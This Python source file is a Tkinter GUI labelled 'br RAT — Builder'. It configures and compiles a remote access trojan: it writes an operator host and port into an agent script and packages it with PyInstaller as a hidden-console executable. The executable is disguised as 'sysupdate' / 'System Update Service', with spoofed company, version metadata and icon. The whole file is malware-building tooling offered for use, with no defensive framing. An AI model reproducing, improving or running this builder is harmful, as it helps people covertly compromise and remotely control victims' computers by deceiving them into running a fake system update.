import os
import sys
import shutil
import subprocess
import tempfile
import threading
import tkinter as tk
from tkinter import ttk, filedialog, messagebox

BUILD_DIR = os.path.join(os.path.dirname(__file__), "build_out")
AGENT_SRC = os.path.join(os.path.dirname(__file__), "agent.py")
COMMON_SRC = os.path.join(os.path.dirname(__file__), "common.py")


class Builder(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("br RAT — Builder")
        self.geometry("520x420")

        self.host = tk.StringVar(value="127.0.0.1")
        self.port = tk.StringVar(value="4444")
        self.exe_name = tk.StringVar(value="sysupdate")
        self.icon_path = tk.StringVar(value="")
        self.version = tk.StringVar(value="1.0.0.0")
        self.company = tk.StringVar(value="")
        self.desc = tk.StringVar(value="System Update Service")
        self.onefile = tk.BooleanVar(value=True)
        self.console = tk.BooleanVar(value=False)
        self.status = tk.StringVar(value="idle")

        self._build_ui()

    def _build_ui(self):
        f = ttk.Frame(self, padding=10)
        f.pack(fill="both", expand=True)

        def row(label, var, browse=None):
            r = ttk.Frame(f); r.pack(fill="x", pady=2)
            ttk.Label(r, text=label, width=18).pack(side="left")
            ttk.Entry(r, textvariable=var).pack(side="left", fill="x", expand=True)
            if browse:
                ttk.Button(r, text="...", width=3, command=browse).pack(side="left")

        row("Host", self.host)
        row("Port", self.port)
        row("EXE name", self.exe_name)
        row("Icon (.ico)", self.icon_path, self._pick_icon)
        row("File version", self.version)
        row("Company", self.company)
        row("Description", self.desc)

        opts = ttk.Frame(f); opts.pack(fill="x", pady=6)
        ttk.Checkbutton(opts, text="onefile", variable=self.onefile).pack(side="left")
        ttk.Checkbutton(opts, text="show console", variable=self.console).pack(side="left", padx=10)

        ttk.Button(f, text="Build .exe", command=self._build_exe).pack(fill="x", pady=8)
        ttk.Label(f, textvariable=self.status).pack(anchor="w")

        self.log_widget = tk.Text(f, height=10, state="disabled")
        self.log_widget.pack(fill="both", expand=True, pady=6)

    def _pick_icon(self):
        p = filedialog.askopenfilename(filetypes=[("Icon", "*.ico"), ("All", "*.*")])
        if p:
            self.icon_path.set(p)

    def _append(self, s):
        self.log_widget.configure(state="normal")
        self.log_widget.insert("end", s + "\n")
        self.log_widget.see("end")
        self.log_widget.configure(state="disabled")

    def _build_exe(self):
        if not os.path.isfile(AGENT_SRC):
            messagebox.showerror("build", "agent.py not found"); return
        host, port = self.host.get().strip(), self.port.get().strip()
        if not host or not port.isdigit():
            messagebox.showerror("build", "bad host/port"); return
        exe = self.exe_name.get().strip() or "agent"
        os.makedirs(BUILD_DIR, exist_ok=True)

        tmp = tempfile.mkdtemp(prefix="ratbuild_")
        shutil.copy(COMMON_SRC, os.path.join(tmp, "common.py"))
        src = open(AGENT_SRC, encoding="utf-8").read()
        src = src.replace('os.environ.get("RAT_HOST", "127.0.0.1")',
                          f'os.environ.get("RAT_HOST", "{host}")')
        src = src.replace('os.environ.get("RAT_PORT", "4444")',
                          f'os.environ.get("RAT_PORT", "{port}")')
        open(os.path.join(tmp, "agent.py"), "w", encoding="utf-8").write(src)

        args = [sys.executable, "-m", "PyInstaller", "--noconfirm", "--clean",
                "--name", exe,
                "--distpath", BUILD_DIR,
                "--workpath", os.path.join(tmp, "build"),
                "--specpath", tmp]
        args += ["--onefile"] if self.onefile.get() else ["--onedir"]
        args += ["--console"] if self.console.get() else ["--noconsole"]
        if self.icon_path.get():
            args += ["--icon", self.icon_path.get()]
        if self.version.get():
            args += ["--version-file", self._version_file(tmp)]
        args += [os.path.join(tmp, "agent.py")]

        self.status.set("building…")
        self._append("$ " + " ".join(args))
        threading.Thread(target=self._run_build,
                         args=(args, tmp, exe), daemon=True).start()

    def _version_file(self, tmp):
        path = os.path.join(tmp, "version.txt")
        v = self.version.get()
        parts = (v.split(".") + ["0", "0", "0", "0"])[:4]
        company = self.company.get() or " "
        desc = self.desc.get() or " "
        with open(path, "w", encoding="utf-8") as f:
            f.write(f"""
VSVersionInfo(
  ffi=FixedFileInfo(filevers=({','.join(parts)}), prodvers=({','.join(parts)}),
                    mask=0x3f, flags=0x0, OS=0x40004, fileType=0x1, subtype=0x0),
  kids=[
    StringFileInfo([StringTable('040904B0', [
        StringStruct('CompanyName', '{company}'),
        StringStruct('FileDescription', '{desc}'),
        StringStruct('FileVersion', '{v}'),
        StringStruct('ProductName', '{desc}'),
        StringStruct('ProductVersion', '{v}'),
    ])]),
    VarFileInfo([VarStruct('Translation', [1033, 1200])])
  ]
)
""")
        return path

    def _run_build(self, args, tmp, exe):
        try:
            p = subprocess.run(args, capture_output=True, text=True,
                               cwd=tmp, timeout=600)
        except Exception as exc:
            err = str(exc)
            self.after(0, lambda err=err: self._done(False, err))
            return
        out = (p.stdout or "") + (p.stderr or "")
        self.after(0, lambda out=out: self._append(out[-4000:]))
        ok = p.returncode == 0 and os.path.isfile(
            os.path.join(BUILD_DIR, exe + (".exe" if os.name == "nt" else "")))
        self.after(0, lambda ok=ok: self._done(ok, None))

    def _done(self, ok, err):
        if ok:
            self.status.set(f"built → {BUILD_DIR}")
            messagebox.showinfo("build", f"done: {BUILD_DIR}")
        else:
            self.status.set("build failed")
            messagebox.showerror("build", err or "see log")


if __name__ == "__main__":
    Builder().mainloop()